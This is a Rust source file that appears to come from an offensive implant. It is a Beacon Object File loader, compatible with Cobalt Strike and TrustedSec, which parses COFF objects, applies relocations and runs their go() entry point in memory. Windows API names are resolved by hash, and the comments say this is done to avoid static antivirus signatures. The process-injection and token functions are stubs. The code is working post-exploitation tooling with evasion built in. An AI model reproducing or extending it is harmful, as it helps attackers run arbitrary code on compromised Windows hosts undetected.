//! BOF (Beacon Object File) loader — COFF parser + in-process executor.
//! Compatible with Cobalt Strike and TrustedSec BOF format (x86_64).

use core::ffi::c_void;
use std::collections::HashMap;
use crate::evasion::api_resolve;

const IMAGE_FILE_MACHINE_AMD64: u16 = 0x8664;
const IMAGE_SYM_CLASS_EXTERNAL: u8 = 2;
const IMAGE_REL_AMD64_ADDR64: u16 = 1;
const IMAGE_REL_AMD64_ADDR32NB: u16 = 3;
const IMAGE_REL_AMD64_REL32: u16 = 4;

// ── API hashes (const-evaluated, no plaintext in binary) ────────────────
const K32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const VIRTUAL_ALLOC_HASH: u32 = api_resolve::djb2(b"VirtualAlloc");
const VIRTUAL_FREE_HASH: u32 = api_resolve::djb2(b"VirtualFree");
const VIRTUAL_PROTECT_HASH: u32 = api_resolve::djb2(b"VirtualProtect");
const LOAD_LIBRARY_A_HASH: u32 = api_resolve::djb2(b"LoadLibraryA");
const GET_PROC_ADDRESS_HASH: u32 = api_resolve::djb2(b"GetProcAddress");

// ── BOF internal symbol hashes (fixed seed, no relation to api_resolve) ─
// Replaces plaintext Beacon* string matching to avoid static signatures.
const fn bof_hash(input: &[u8]) -> u32 {
    let mut hash: u32 = 0x4F42_B0F1;
    let mut i = 0;
    while i < input.len() {
        hash = hash.wrapping_mul(31).wrapping_add(input[i] as u32);
        i += 1;
    }
    hash
}

const H_DATA_PARSE: u32 = bof_hash(b"BeaconDataParse");
const H_DATA_INT: u32 = bof_hash(b"BeaconDataInt");
const H_DATA_SHORT: u32 = bof_hash(b"BeaconDataShort");
const H_DATA_LENGTH: u32 = bof_hash(b"BeaconDataLength");
const H_DATA_EXTRACT: u32 = bof_hash(b"BeaconDataExtract");
const H_FORMAT_ALLOC: u32 = bof_hash(b"BeaconFormatAlloc");
const H_FORMAT_RESET: u32 = bof_hash(b"BeaconFormatReset");
const H_FORMAT_FREE: u32 = bof_hash(b"BeaconFormatFree");
const H_FORMAT_APPEND: u32 = bof_hash(b"BeaconFormatAppend");
const H_FORMAT_PRINTF: u32 = bof_hash(b"BeaconFormatPrintf");
const H_FORMAT_TOSTRING: u32 = bof_hash(b"BeaconFormatToString");
const H_FORMAT_INT: u32 = bof_hash(b"BeaconFormatInt");
const H_OUTPUT: u32 = bof_hash(b"BeaconOutput");
const H_PRINTF: u32 = bof_hash(b"BeaconPrintf");
const H_USE_TOKEN: u32 = bof_hash(b"BeaconUseToken");
const H_REVERT_TOKEN: u32 = bof_hash(b"BeaconRevertToken");
const H_IS_ADMIN: u32 = bof_hash(b"BeaconIsAdmin");
const H_GET_SPAWNTO: u32 = bof_hash(b"BeaconGetSpawnTo");
const H_SPAWN_TEMP: u32 = bof_hash(b"BeaconSpawnTemporaryProcess");
const H_INJECT_PROC: u32 = bof_hash(b"BeaconInjectProcess");
const H_INJECT_TEMP: u32 = bof_hash(b"BeaconInjectTemporaryProcess");
const H_CLEANUP_PROC: u32 = bof_hash(b"BeaconCleanupProcess");
const H_TO_WIDE: u32 = bof_hash(b"toWideChar");
const H_SEH_HANDLER: u32 = bof_hash(b"__C_specific_handler");

fn r16(d: &[u8], o: usize) -> u16 { u16::from_le_bytes([d[o], d[o+1]]) }
fn r32(d: &[u8], o: usize) -> u32 { u32::from_le_bytes([d[o], d[o+1], d[o+2], d[o+3]]) }
fn ri16(d: &[u8], o: usize) -> i16 { i16::from_le_bytes([d[o], d[o+1]]) }

use std::sync::Mutex;
static BOF_OUTPUT: Mutex<Vec<u8>> = Mutex::new(Vec::new());

// ── Beacon Data API ─────────────────────────────────────────────────────

#[repr(C)]
struct DataP { original: *const u8, buffer: *const u8, length: i32, size: i32 }

unsafe extern "C" fn b_data_parse(p: *mut DataP, buf: *const u8, sz: i32) {
    if p.is_null() || buf.is_null() { return; }
    (*p).original = buf;
    (*p).buffer = buf.add(4);
    (*p).length = sz - 4;
    (*p).size = sz - 4;
}
unsafe extern "C" fn b_data_int(p: *mut DataP) -> i32 {
    if p.is_null() || (*p).length < 4 { return 0; }
    let v = core::ptr::read_unaligned((*p).buffer as *const i32);
    (*p).buffer = (*p).buffer.add(4); (*p).length -= 4; v
}
unsafe extern "C" fn b_data_short(p: *mut DataP) -> i16 {
    if p.is_null() || (*p).length < 2 { return 0; }
    let v = core::ptr::read_unaligned((*p).buffer as *const i16);
    (*p).buffer = (*p).buffer.add(2); (*p).length -= 2; v
}
unsafe extern "C" fn b_data_length(p: *mut DataP) -> i32 {
    if p.is_null() { 0 } else { (*p).length }
}
unsafe extern "C" fn b_data_extract(p: *mut DataP, sz: *mut i32) -> *const u8 {
    if p.is_null() || (*p).length < 4 { return core::ptr::null(); }
    let len = core::ptr::read_unaligned((*p).buffer as *const i32);
    (*p).buffer = (*p).buffer.add(4); (*p).length -= 4;
    if len < 0 || len > (*p).length { return core::ptr::null(); }
    let ptr = (*p).buffer;
    (*p).buffer = (*p).buffer.add(len as usize); (*p).length -= len;
    if !sz.is_null() { *sz = len; }
    ptr
}

// ── Beacon Format API ───────────────────────────────────────────────────

#[repr(C)]
struct FormatP { original: *mut u8, buffer: *mut u8, length: i32, size: i32 }

unsafe extern "C" fn b_format_alloc(f: *mut FormatP, maxsz: i32) {
    if f.is_null() { return; }
    let buf = vec![0u8; maxsz as usize].into_boxed_slice();
    let ptr = Box::into_raw(buf) as *mut u8;
    (*f).original = ptr; (*f).buffer = ptr; (*f).length = 0; (*f).size = maxsz;
}
unsafe extern "C" fn b_format_reset(f: *mut FormatP) {
    if f.is_null() { return; }
    (*f).buffer = (*f).original; (*f).length = 0;
}
unsafe extern "C" fn b_format_free(f: *mut FormatP) {
    if f.is_null() || (*f).original.is_null() { return; }
    let _ = Box::from_raw(core::slice::from_raw_parts_mut((*f).original, (*f).size as usize));
    (*f).original = core::ptr::null_mut();
}
unsafe extern "C" fn b_format_append(f: *mut FormatP, text: *const u8, len: i32) {
    if f.is_null() || text.is_null() { return; }
    let avail = (*f).size - (*f).length;
    let copy = len.min(avail);
    if copy > 0 {
        core::ptr::copy_nonoverlapping(text, (*f).buffer, copy as usize);
        (*f).buffer = (*f).buffer.add(copy as usize);
        (*f).length += copy;
    }
}
unsafe extern "C" fn b_format_printf(f: *mut FormatP, fmt: *const u8, _args: ...) {
    if f.is_null() || fmt.is_null() { return; }
    let mut n = 0; while *fmt.add(n) != 0 { n += 1; }
    b_format_append(f, fmt, n as i32);
}
unsafe extern "C" fn b_format_tostring(f: *mut FormatP, sz: *mut i32) -> *const u8 {
    if f.is_null() { return core::ptr::null(); }
    if !sz.is_null() { *sz = (*f).length; }
    (*f).original
}
unsafe extern "C" fn b_format_int(f: *mut FormatP, val: i32) {
    let be = val.to_be_bytes();
    b_format_append(f, be.as_ptr(), 4);
}

// ── Beacon Output API ───────────────────────────────────────────────────

unsafe extern "C" fn b_output(_ty: i32, data: *const u8, len: i32) {
    if !data.is_null() && len > 0 {
        if let Ok(mut b) = BOF_OUTPUT.lock() {
            b.extend_from_slice(core::slice::from_raw_parts(data, len as usize));
        }
    }
}

unsafe extern "C" fn b_printf(_ty: i32, fmt: *const u8, _args: ...) {
    if fmt.is_null() { return; }
    let mut n = 0; while *fmt.add(n) != 0 { n += 1; }
    if let Ok(mut b) = BOF_OUTPUT.lock() {
        b.extend_from_slice(core::slice::from_raw_parts(fmt, n));
        b.push(b'\n');
    }
}

// ── Beacon stubs (no-ops for now) ───────────────────────────────────────

unsafe extern "C" fn b_use_token(_h: *mut c_void) -> i32 { 0 }
unsafe extern "C" fn b_revert_token() {}
unsafe extern "C" fn b_is_admin() -> i32 { 0 }
unsafe extern "C" fn b_get_spawnto(_x86: i32, _buf: *mut u8, _len: i32) {}
unsafe extern "C" fn b_inject(_h: *mut c_void, _pid: i32, _p: *const u8, _pl: i32, _po: i32, _a: *const u8, _al: i32) {}
unsafe extern "C" fn b_spawn(_x86: i32, _ign: i32, _si: *mut c_void, _pi: *mut c_void) -> i32 { 0 }
unsafe extern "C" fn b_inject_temp(_pi: *mut c_void, _p: *const u8, _pl: i32, _po: i32, _a: *const u8, _al: i32) {}
unsafe extern "C" fn b_cleanup_process(_pi: *mut c_void) {}
unsafe extern "C" fn b_to_wide(src: *const u8, dst: *mut u16, max: i32) -> i32 {
    if src.is_null() || dst.is_null() { return 0; }
    let mut i = 0;
    while *src.add(i) != 0 && (i as i32) < max - 1 { *dst.add(i) = *src.add(i) as u16; i += 1; }
    *dst.add(i) = 0; i as i32
}

// ── Symbol resolution ───────────────────────────────────────────────────

fn resolve_internal(name: &str) -> Option<usize> {
    let h = bof_hash(name.as_bytes());
    match h {
        H_DATA_PARSE => Some(b_data_parse as usize),
        H_DATA_INT => Some(b_data_int as usize),
        H_DATA_SHORT => Some(b_data_short as usize),
        H_DATA_LENGTH => Some(b_data_length as usize),
        H_DATA_EXTRACT => Some(b_data_extract as usize),
        H_FORMAT_ALLOC => Some(b_format_alloc as usize),
        H_FORMAT_RESET => Some(b_format_reset as usize),
        H_FORMAT_FREE => Some(b_format_free as usize),
        H_FORMAT_APPEND => Some(b_format_append as usize),
        H_FORMAT_PRINTF => Some(b_format_printf as usize),
        H_FORMAT_TOSTRING => Some(b_format_tostring as usize),
        H_FORMAT_INT => Some(b_format_int as usize),
        H_OUTPUT => Some(b_output as usize),
        H_PRINTF => Some(b_printf as usize),
        H_USE_TOKEN => Some(b_use_token as usize),
        H_REVERT_TOKEN => Some(b_revert_token as usize),
        H_IS_ADMIN => Some(b_is_admin as usize),
        H_GET_SPAWNTO => Some(b_get_spawnto as usize),
        H_SPAWN_TEMP => Some(b_spawn as usize),
        H_INJECT_PROC => Some(b_inject as usize),
        H_INJECT_TEMP => Some(b_inject_temp as usize),
        H_CLEANUP_PROC => Some(b_cleanup_process as usize),
        H_TO_WIDE => Some(b_to_wide as usize),
        H_SEH_HANDLER => Some(0),
        _ => None,
    }
}

unsafe fn resolve_winapi(lib_func: &str) -> Option<usize> {
    let (lib, func) = lib_func.split_once('$')?;

    let k32 = api_resolve::get_module_by_hash(K32_HASH)?;
    let p_load: unsafe extern "system" fn(*const u8) -> *mut c_void =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, LOAD_LIBRARY_A_HASH)?);
    let p_getproc: unsafe extern "system" fn(*mut c_void, *const u8) -> *mut c_void =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, GET_PROC_ADDRESS_HASH)?);

    let mut dll_name = format!("{}.dll\0", lib.to_lowercase());
    if lib.to_lowercase().ends_with(".dll") {
        dll_name = format!("{}\0", lib);
    }
    let hmod = p_load(dll_name.as_ptr());
    if hmod.is_null() { return None; }

    let mut func_name = func.to_string();
    func_name.push('\0');
    let addr = p_getproc(hmod, func_name.as_ptr());
    if addr.is_null() { None } else { Some(addr as usize) }
}

unsafe fn resolve_global(name: &str) -> Option<usize> {
    let k32 = api_resolve::get_module_by_hash(K32_HASH)?;
    let p_getproc: unsafe extern "system" fn(*mut c_void, *const u8) -> *mut c_void =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, GET_PROC_ADDRESS_HASH)?);

    // Hash-compare known global symbols instead of string matching
    const H_LOAD_LIBRARY_A: u32 = bof_hash(b"LoadLibraryA");
    const H_GET_PROC_ADDR: u32 = bof_hash(b"GetProcAddress");
    const H_GET_MODULE_HANDLE_A: u32 = bof_hash(b"GetModuleHandleA");
    const H_FREE_LIBRARY: u32 = bof_hash(b"FreeLibrary");

    let h = bof_hash(name.as_bytes());
    match h {
        H_LOAD_LIBRARY_A | H_GET_PROC_ADDR | H_GET_MODULE_HANDLE_A | H_FREE_LIBRARY => {
            let mut n = name.to_string(); n.push('\0');
            let addr = p_getproc(k32, n.as_ptr());
            if addr.is_null() { None } else { Some(addr as usize) }
        }
        _ => None,
    }
}

// ── COFF Loader ─────────────────────────────────────────────────────────

pub fn execute(bof_bytes: &[u8], args: &[u8]) -> (bool, String) {
    unsafe { run_bof(bof_bytes, args) }
}

// Section characteristics flags
const IMAGE_SCN_CNT_CODE: u32 = 0x00000020;
const IMAGE_SCN_MEM_EXECUTE: u32 = 0x20000000;

unsafe fn run_bof(d: &[u8], args: &[u8]) -> (bool, String) {
    if let Ok(mut b) = BOF_OUTPUT.lock() { b.clear(); }
    if d.len() < 20 { return (false, "too small".into()); }

    let machine = r16(d, 0);
    if machine != IMAGE_FILE_MACHINE_AMD64 { return (false, format!("bad machine: 0x{machine:04X}")); }

    let nsec = r16(d, 2) as usize;
    let sym_off = r32(d, 8) as usize;
    let nsym = r32(d, 12) as usize;
    let opt_hdr = r16(d, 16) as usize;
    let sec_start = 20 + opt_hdr;
    let str_off = sym_off + nsym * 18;

    let get_name = |i: usize| -> String {
        let b = sym_off + i * 18;
        if d[b] == 0 && d[b+1] == 0 && d[b+2] == 0 && d[b+3] == 0 {
            let o = r32(d, b + 4) as usize;
            let s = &d[str_off + o..];
            let e = s.iter().position(|&c| c == 0).unwrap_or(s.len());
            String::from_utf8_lossy(&s[..e]).to_string()
        } else {
            let s = &d[b..b+8];
            let e = s.iter().position(|&c| c == 0).unwrap_or(8);
            String::from_utf8_lossy(&s[..e]).to_string()
        }
    };

    // Resolve VirtualAlloc / VirtualFree / VirtualProtect via const hashes
    let k32 = api_resolve::get_module_by_hash(K32_HASH)
        .ok_or(()).map_err(|_| ()).unwrap();
    let va: unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, VIRTUAL_ALLOC_HASH).unwrap());
    let vf: unsafe extern "system" fn(*mut c_void, usize, u32) -> i32 =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, VIRTUAL_FREE_HASH).unwrap());
    let vp: unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32 =
        core::mem::transmute(api_resolve::get_export_by_hash(k32, VIRTUAL_PROTECT_HASH).unwrap());

    // Count __imp_ externals to reserve GOT space inside the block.
    let mut got_count = 0usize;
    for i in 0..nsym {
        let sb = sym_off + i * 18;
        if d[sb + 16] == IMAGE_SYM_CLASS_EXTERNAL && ri16(d, sb + 12) == 0 {
            let name = get_name(i);
            if name.starts_with("__imp_") { got_count += 1; }
        }
    }

    // Calculate total size: page-aligned sections + GOT at the end.
    // Single contiguous block keeps all REL32 offsets in range.
    let page_size = 0x1000usize;
    let mut sec_offsets: Vec<usize> = Vec::new();
    let mut sec_sizes: Vec<usize> = Vec::new();
    let mut sec_is_code: Vec<bool> = Vec::new();
    let mut total_size = 0usize;
    for i in 0..nsec {
        let sh = sec_start + i * 40;
        let raw_sz = r32(d, sh + 16) as usize;
        let virt_sz = r32(d, sh + 8) as usize;
        let characteristics = r32(d, sh + 36);
        let sz = raw_sz.max(virt_sz).max(64);
        let aligned = (total_size + page_size - 1) & !(page_size - 1);
        sec_offsets.push(aligned);
        sec_sizes.push(sz);
        let is_code = (characteristics & IMAGE_SCN_CNT_CODE) != 0
            || (characteristics & IMAGE_SCN_MEM_EXECUTE) != 0;
        sec_is_code.push(is_code);
        total_size = aligned + sz;
    }
    let got_offset = (total_size + 7) & !7; // 8-byte aligned
    total_size = got_offset + got_count * 8;

    let block = va(core::ptr::null_mut(), total_size, 0x3000, 0x04) as *mut u8;
    if block.is_null() { return (false, "alloc fail".into()); }
    core::ptr::write_bytes(block, 0, total_size);

    let mut bases: Vec<*mut u8> = Vec::new();
    for i in 0..nsec {
        let sh = sec_start + i * 40;
        let raw_sz = r32(d, sh + 16) as usize;
        let raw_ptr = r32(d, sh + 20) as usize;
        let base = block.add(sec_offsets[i]);
        if raw_sz > 0 && raw_ptr > 0 {
            core::ptr::copy_nonoverlapping(d.as_ptr().add(raw_ptr), base, raw_sz);
        }
        bases.push(base);
    }

    // Resolve externals → GOT slots live inside the block
    let got_base = block.add(got_offset) as *mut usize;
    let mut got_idx = 0usize;
    let mut sym_addrs: HashMap<usize, usize> = HashMap::new();

    for i in 0..nsym {
        let sb = sym_off + i * 18;
        let sc = d[sb + 16];
        let sec_num = ri16(d, sb + 12);
        if sc != IMAGE_SYM_CLASS_EXTERNAL || sec_num != 0 { continue; }

        let name = get_name(i);
        let clean = name.strip_prefix("__imp_").unwrap_or(&name);

        let addr = resolve_internal(clean)
            .or_else(|| resolve_global(clean))
            .or_else(|| resolve_winapi(clean));

        if let Some(a) = addr {
            if name.starts_with("__imp_") {
                let slot = got_base.add(got_idx);
                *slot = a;
                sym_addrs.insert(i, slot as usize);
                got_idx += 1;
            } else {
                sym_addrs.insert(i, a);
            }
        }
    }

    // Apply relocations
    for si in 0..nsec {
        let sh = sec_start + si * 40;
        let nreloc = r16(d, sh + 32) as usize;
        if nreloc == 0 { continue; }
        let reloc_off = r32(d, sh + 24) as usize;

        for ri in 0..nreloc {
            let ro = reloc_off + ri * 10;
            let rva = r32(d, ro) as usize;
            let sym_idx = r32(d, ro + 4) as usize;
            let rtype = r16(d, ro + 8);
            let patch = bases[si].add(rva);

            let sb = sym_off + sym_idx * 18;
            let sec_num = ri16(d, sb + 12);
            let sym_val = r32(d, sb + 8) as usize;
            let sym_sc = d[sb + 16];

            let target = if sym_sc == IMAGE_SYM_CLASS_EXTERNAL && sec_num == 0 {
                match sym_addrs.get(&sym_idx) { Some(&a) => a, None => continue }
            } else if sec_num > 0 {
                let ti = (sec_num - 1) as usize;
                if ti < bases.len() { bases[ti] as usize + sym_val } else { continue }
            } else { continue };

            match rtype {
                IMAGE_REL_AMD64_ADDR64 => {
                    let addend = core::ptr::read_unaligned(patch as *const i64) as isize;
                    core::ptr::write_unaligned(patch as *mut u64, (target as isize + addend) as u64);
                }
                IMAGE_REL_AMD64_ADDR32NB => {
                    let addend = core::ptr::read_unaligned(patch as *const i32) as isize;
                    let delta = (target as isize) + addend - (block as isize);
                    core::ptr::write_unaligned(patch as *mut i32, delta as i32);
                }
                4..=9 => {
                    let extra = (rtype - 4) as isize;
                    let addend = core::ptr::read_unaligned(patch as *const i32) as isize;
                    let delta = (target as isize) + addend - (patch as isize) - 4 - extra;
                    core::ptr::write_unaligned(patch as *mut i32, delta as i32);
                }
                _ => {}
            }
        }
    }

    // After relocations: promote code sections from RW → RX
    for i in 0..nsec {
        if sec_is_code[i] {
            let mut old: u32 = 0;
            vp(bases[i] as _, sec_sizes[i], 0x20, &mut old); // PAGE_EXECUTE_READ
        }
    }

    // Find and call go()
    let mut entry: Option<*const u8> = None;
    for i in 0..nsym {
        let name = get_name(i);
        if name == "go" || name == "_go" {
            let sb = sym_off + i * 18;
            let sec_num = ri16(d, sb + 12);
            let val = r32(d, sb + 8) as usize;
            if sec_num > 0 {
                let si = (sec_num - 1) as usize;
                if si < bases.len() { entry = Some(bases[si].add(val)); }
            }
            break;
        }
    }

    let go = match entry {
        Some(f) => f,
        None => { vf(block as _, 0, 0x8000); return (false, "'go' not found".into()); }
    };

    type GoFn = unsafe extern "C" fn(*const u8, u32);
    let go_fn: GoFn = core::mem::transmute(go);
    let (a_ptr, a_len) = if args.is_empty() { (core::ptr::null(), 0u32) } else { (args.as_ptr(), args.len() as u32) };
    go_fn(a_ptr, a_len);

    // Collect output
    let output = BOF_OUTPUT.lock().map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default();

    // Cleanup — single contiguous block
    vf(block as _, 0, 0x8000);

    (true, output)
}
